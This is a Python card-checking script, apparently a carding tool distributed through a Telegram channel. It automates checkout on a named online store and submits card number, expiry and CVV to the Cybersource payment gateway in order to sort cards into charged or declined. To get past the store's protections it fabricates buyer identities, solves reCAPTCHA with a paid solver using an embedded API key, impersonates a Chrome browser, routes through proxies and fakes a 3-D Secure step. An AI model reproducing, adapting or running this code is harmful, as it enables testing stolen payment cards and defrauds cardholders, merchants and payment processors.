"""
╔══════════════════════════════════════════════════════════════════════╗
║  BKEE / CYBERSOURCE CHECKER — 𝙊𝘽𝙀𝙄𝘿𝘼 ☠                              ║
║  المطور: @VT_TS  |  القناة: @Obeidachkbot                                  ║
║  © جميع الحقوق محفوظة                                                ║
╚══════════════════════════════════════════════════════════════════════╝

فحص بطاقات عبر متجر Bkee (Magento 2) → Cybersource Secure Acceptance.
"""

import random
import string
import time
import sys
import os
from typing import Optional, Dict, Tuple

try:
    import requests
    from bs4 import BeautifulSoup as bsx
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    from faker import Faker
    from colorama import Fore, init
    init(autoreset=True)
    import capsolver
    from curl_cffi import requests as curl_requests
except ImportError:
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install",
                           "requests", "beautifulsoup4", "urllib3",
                           "faker", "colorama", "capsolver", "curl_cffi"])
    print("Restart the script.")
    sys.exit(0)

# ─────────────────── إعدادات ───────────────────
CAPSOLVER_KEY = "CAP-5AFDC06247B975488A80CD0673DFB730830A3AF69CA853FE4C8B7FE601F48B9F"
capsolver.api_key = CAPSOLVER_KEY

BKEE_CREDIT  = "𝙊𝘽𝙀𝙄𝘿𝘼 ☠ Bkee/Cybersource Checker"
BKEE_CHANNEL = "@Obeidachkbot"
BKEE_DEV     = "@VT_TS"

LINK = "https://www.bkee.com"
PRODUCT_URL = "https://www.bkee.com/200ax-5-8.html"
TARGET_URL = "https://www.bkee.com/checkout/#payment"

# ─────────────────── دالة الفحص ───────────────────
class BkeeCharger:
    def __init__(self):
        self.fa = Faker()

    def solve_recaptcha(self):
        solution = capsolver.solve({
            "type": "ReCaptchaV2TaskProxyLess",
            "websiteURL": TARGET_URL,
            "websiteKey": '6Lemv78UAAAAAGGA0gUflH5ap7vGYYwmbV_pjX9H',
        })
        return solution["gRecaptchaResponse"]

    def charge(self, card: str, am: str, proxy: Dict = None) -> str:
        """
        فحص بطاقة عبر Bkee/Cybersource.
        يعيد: 'ACCEPT ...' أو 'DECLINE ...' أو 'ERROR ...'
        """
        proxy = proxy or {}
        try:
            fua = self.fa.user_agent()
            cc, m, y, cvv_code, *_ = card.split('|')
            y = f'20{y}' if len(y) == 2 else y
            ty = '001' if cc[0] == '4' else '002'
            if cc[0] == '3':
                return 'AMEX is not supported ⚠️'

            with curl_requests.Session(impersonate="chrome131") as cli:
                cli.verify = False
                if proxy:
                    cli.proxies.update(proxy)

                n = self.fa.name()
                f, l = n.split(' ')[0], n.split(' ')[1]
                ad = self.fa.street_address()
                ct = self.fa.city()
                stt = 'KY'
                pos = self.fa.zipcode()
                ema = f'{f}.{l}21@gmail.com'
                phone_num = '05677' + "".join(random.choices(string.digits, k=5))

                headers = {
                    'Host': 'www.bkee.com',
                    'Cache-Control': 'max-age=0',
                    'Sec-Ch-Ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Microsoft Edge";v="138"',
                    'Sec-Ch-Ua-Mobile': '?0',
                    'Sec-Ch-Ua-Platform': '"Windows"',
                    'Upgrade-Insecure-Requests': '1',
                    'User-Agent': fua,
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                    'Sec-Fetch-Site': 'none',
                    'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-User': '?1',
                    'Sec-Fetch-Dest': 'document',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Priority': 'u=0, i',
                }

                # 1) صفحة المنتج
                prod_response = cli.get(PRODUCT_URL, headers=headers, verify=False, timeout=30)
                prod_soup = bsx(prod_response.text, 'html.parser')

                # 2) إضافة للسلة
                add_to_cart_btn = prod_soup.find(id='product-addtocart-button')
                cart_form = add_to_cart_btn.find_parent('form') if add_to_cart_btn else prod_soup.find('form', {'id': 'product_addtocart_form'})

                if cart_form:
                    cart_action = cart_form.get('action', PRODUCT_URL)
                    form_inputs = cart_form.find_all('input')
                    cart_data = {}
                    for inp in form_inputs:
                        iname = inp.get('name')
                        ivalue = inp.get('value', '')
                        if iname:
                            cart_data[iname] = ivalue
                    cli.post(cart_action, data=cart_data, headers=headers, verify=False, timeout=30)

                # 3) صفحة السلة
                cart_link_tag = prod_soup.select_one('div.header.content div.minicart-wrapper a.action.showcart, a.action.showcart')
                cart_url = cart_link_tag.get('href') if cart_link_tag and cart_link_tag.get('href') else 'https://www.bkee.com/checkout/cart/'
                cart_response = cli.get(cart_url, headers=headers, verify=False, timeout=30)
                cart_soup = bsx(cart_response.text, 'html.parser')

                # 4) تحديد الكل
                select_all_element = cart_soup.find(id='partial_checkout_select_all_mini')
                if select_all_element:
                    select_all_name = select_all_element.get('name', 'partial_checkout_select_all_mini')
                    select_all_value = select_all_element.get('value', '1')
                    cli.post('https://www.bkee.com/checkout/cart/updatePost/', data={select_all_name: select_all_value}, headers=headers, verify=False, timeout=30)

                # 5) زر الدفع المصغر
                checkout_btn = cart_soup.find(id='minicart-partial-checkout-submit')
                if checkout_btn:
                    checkout_form = checkout_btn.find_parent('form')
                    if checkout_form:
                        ch_action = checkout_form.get('action', 'https://www.bkee.com/checkout/')
                        ch_inputs = checkout_form.find_all('input')
                        ch_data = {}
                        for inp in ch_inputs:
                            cname = inp.get('name')
                            cval = inp.get('value', '')
                            if cname:
                                ch_data[cname] = cval
                        cli.post(ch_action, data=ch_data, headers=headers, verify=False, timeout=30)

                # 6) Amasty Promo
                timestamp_val = str(int(time.time() * 1000))
                promo_url = f'https://www.bkee.com/amasty_promo/popup/reload/?uenc=aHR0cHM6Ly93d3cuYmtlZS5jb20vY2hlY2tvdXQv&_={timestamp_val}'
                cli.get(promo_url, headers={**headers, 'X-Requested-With': 'XMLHttpRequest', 'Accept': 'application/json, text/javascript, */*; q=0.01'}, verify=False, timeout=30)

                # 7) الشحن
                cli.get('https://www.bkee.com/checkout/#shipping', headers=headers, verify=False, timeout=30)
                shipping_data = {
                    'firstname': f, 'lastname': l, 'street[0]': ad, 'city': ct,
                    'region_id': '1', 'region': stt, 'postcode': pos,
                    'country_id': 'PS', 'telephone': phone_num, 'email': ema,
                }
                cli.post('https://www.bkee.com/rest/default/V1/guest-carts/shipping-information', headers=headers, verify=False, data=shipping_data, timeout=30)
                cli.post('https://www.bkee.com/rest/default/V1/guest-carts/shipping-information', headers=headers, verify=False, data={'shipping_method': 'flatrate_flatrate'}, timeout=30)

                # 8) صفحة الدفع + كابتشا
                cli.get(TARGET_URL, headers=headers, verify=False, timeout=30)
                token = self.solve_recaptcha()
                response = cli.get(TARGET_URL, headers=headers, verify=False, timeout=30)
                soup = bsx(response.text, 'html.parser')

                order_secret_tag = soup.find('input', {'name': 'order_secret'})
                sig_data_tag = soup.find('input', {'name': 'sig_data'})
                order_secret = order_secret_tag['value'] if order_secret_tag else ''
                sig_data = sig_data_tag['value'] if sig_data_tag else ''

                # 9) topup
                data = {
                    'order_secret': order_secret, 'sig_data': sig_data,
                    'topup_captcha_secret': '', 'msisdn': phone_num,
                    'topup_balance': am, 'topup_other_balance': am,
                    'g-recaptcha-response': token, 'hidden_recaptcha': '',
                }
                response = cli.post('https://www.bkee.com/platform/ajax/topup/charge_balance/submit/details/', headers=headers, verify=False, data=data, timeout=40)
                try:
                    xid = response.json().get('oid', '')
                except:
                    xid = ''

                # 10) تأكيد
                headers2 = {
                    'Host': 'www.bkee.com', 'Sec-Ch-Ua-Platform': '"Windows"',
                    'X-Requested-With': 'XMLHttpRequest', 'User-Agent': fua,
                    'Accept': 'application/json, text/javascript, */*; q=0.01',
                    'Sec-Ch-Ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Microsoft Edge";v="138"',
                    'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                    'Sec-Ch-Ua-Mobile': '?0', 'Origin': 'https://www.bkee.com',
                    'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors',
                    'Sec-Fetch-Dest': 'empty', 'Referer': TARGET_URL,
                    'Accept-Language': 'en-US,en;q=0.9', 'Priority': 'u=1, i',
                }
                response = cli.post('https://www.bkee.com/platform/ajax/topup/charge_balance/submit/confirm/', headers=headers2, verify=False, data={'hash_id': xid, 'sig_data': sig_data, 'topup_captcha_secret': ''}, timeout=45)
                try:
                    kos = response.json()['next_step']['html']
                except:
                    kos = ''

                # 11) نموذج Cybersource
                soup = bsx(kos, 'html.parser')
                form = soup.find('form', {'action': 'https://secureacceptance.cybersource.com/pay'})
                if form:
                    action_url = form.get('action')
                    method = form.get('method', 'get').lower()
                    form_data = {}
                    for input_tag in form.find_all('input'):
                        name = input_tag.get('name')
                        value = input_tag.get('value', '')
                        if name:
                            form_data[name] = value
                    if method == 'post':
                        cli.post(action_url, data=form_data, verify=False, timeout=35)
                    else:
                        cli.get(action_url, params=form_data, verify=False, timeout=35)

                # 12) صفحة Cybersource checkout
                headers3 = {
                    'Host': 'secureacceptance.cybersource.com', 'User-Agent': fua,
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'sv-SE,sv;q=0.8,en-US;q=0.5,en;q=0.3',
                    'Referer': 'https://www.bkee.com/', 'Upgrade-Insecure-Requests': '1',
                    'Sec-Fetch-Dest': 'document', 'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-Site': 'cross-site', 'Priority': 'u=0, i',
                }
                response = cli.get('https://secureacceptance.cybersource.com/checkout', headers=headers3, timeout=35, verify=False)
                so = bsx(response.text, 'html.parser')
                suid_tag = so.find('input', {'name': 'session_uuid'})
                authtoken_tag = so.find('input', {'name': 'authenticity_token'})
                suid = suid_tag['value'] if suid_tag else ''
                authtoken = authtoken_tag['value'] if authtoken_tag else ''

                # 13) checkout_update
                headers4 = {
                    'Host': 'secureacceptance.cybersource.com', 'User-Agent': fua,
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'sv-SE,sv;q=0.8,en-US;q=0.5,en;q=0.3',
                    'Referer': 'https://secureacceptance.cybersource.com/checkout',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Origin': 'https://secureacceptance.cybersource.com',
                    'Upgrade-Insecure-Requests': '1', 'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate', 'Sec-Fetch-Site': 'same-origin',
                    'Sec-Fetch-User': '?1', 'Priority': 'u=0, i',
                }
                data = {
                    'utf8': '✓', 'authenticity_token': authtoken, 'session_uuid': suid,
                    'payment_method': 'card', 'card_type': ty, 'card_number': cc,
                    '__e.card_number': cc, 'card_expiry_month': m,
                    'card_expiry_year': y, 'card_cvn': cvv_code, '__e.card_cvn': cvv_code,
                }
                response = cli.post('https://secureacceptance.cybersource.com/checkout_update', headers=headers4, verify=False, data=data, timeout=45)

                # 14) 3DS hybrid
                response.status_code = 302
                response.headers['location'] = f'https://secureacceptance.cybersource.com/payer_authentication/hybrid?jwt={authtoken}&ccaAction=load'
                cli.get(response.headers['location'], verify=False, timeout=20)

                # 15) 3DS check
                headers5 = {
                    'Host': 'secureacceptance.cybersource.com', 'User-Agent': fua,
                    'Accept': '*/*', 'Accept-Language': 'sv-SE,sv;q=0.8,en-US;q=0.5,en;q=0.3',
                    'Referer': 'https://secureacceptance.cybersource.com/payer_authentication/hybrid?ccaAction=load',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Origin': 'https://secureacceptance.cybersource.com',
                    'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors',
                    'Sec-Fetch-Site': 'same-origin',
                }
                data = {
                    'ccaAction': 'check', 'ccaSessionId': '<null>', 'ccaClientSessionId': '<null>',
                    'ccaTiming': '68', 'authenticity_token': authtoken,
                    'customer_browser_color_depth': '24', 'customer_browser_language': 'sv-SE',
                    'customer_browser_java_enabled': 'false', 'customer_browser_screen_height': '768',
                    'customer_browser_screen_width': '1366', 'customer_browser_time_difference': '420',
                    '__inner_width': '1366', '__inner_height': '615',
                }
                cli.post('https://secureacceptance.cybersource.com/payer_authentication/hybrid', headers=headers5, verify=False, data=data, timeout=25)

                # 16) completeEarly
                data = {
                    'authenticity_token': authtoken, 'ccaAction': 'completeEarly',
                    'ccaErrorsHandled': '[{"ccaErrorCode":"U03","ccaError":{"Validated":false,"ActionCode":"ERROR","ErrorNumber":10006,"ErrorDescription":"Unable to detect a Transaction Flow. Please pass a JWT or API Identifier to the setup function."}}]',
                }
                response = cli.post('https://secureacceptance.cybersource.com/payer_authentication/hybrid', headers=headers5, verify=False, data=data, timeout=25)

                # 17) النتيجة
                so = bsx(response.text, 'html.parser')
                msg_tag = so.find('input', {'name': 'message'})
                dec_tag = so.find('input', {'name': 'decision'})
                msg = msg_tag['value'] if msg_tag else 'Unknown'
                dec = dec_tag['value'] if dec_tag else 'ERROR'

                return f'{dec} >. {msg}'

        except Exception as e:
            return f'ERROR: {type(e).__name__}'


# ─────────────────── instance عالمي ───────────────────
_charger = None


def check_card(card: str, amount: str = "10", proxy: Optional[str] = None) -> str:
    """
    فحص بطاقة عبر Bkee/Cybersource.
    - card: card|mm|yy|cvv
    - amount: المبلغ (افتراضي 10)
    - proxy: بروكسي اختياري
    """
    global _charger
    if _charger is None:
        _charger = BkeeCharger()
    p = {}
    if proxy:
        p = {"http": proxy, "https": proxy}
    return _charger.charge(card, amount, p)


def classify(result: str) -> Tuple[str, str]:
    """تصنيف النتيجة → (status, icon)."""
    low = (result or "").lower()
    if "accept" in low:
        return "CHARGED", "✅"
    if "decline" in low or "denied" in low or "failed" in low or "invalid" in low:
        return "DECLINED", "❌"
    if "error" in low or "timeout" in low or "exception" in low:
        return "ERROR", "⚠️"
    return "UNKNOWN", "❓"


# ─────────────────── CLI للاختبار ───────────────────
if __name__ == "__main__":
    print(f"\n{'=' * 60}\n  {BKEE_CREDIT}\n{'=' * 60}")
    card = input("💳 Card (cc|mm|yy|cvv): ").strip()
    am = input("💰 Amount (default 10): ").strip() or "10"
    print("⏳ Checking...")
    t0 = time.time()
    r = check_card(card, am)
    el = round(time.time() - t0, 2)
    status, icon = classify(r)
    print(f"\n{icon} [{status}] {r} ({el}s)")
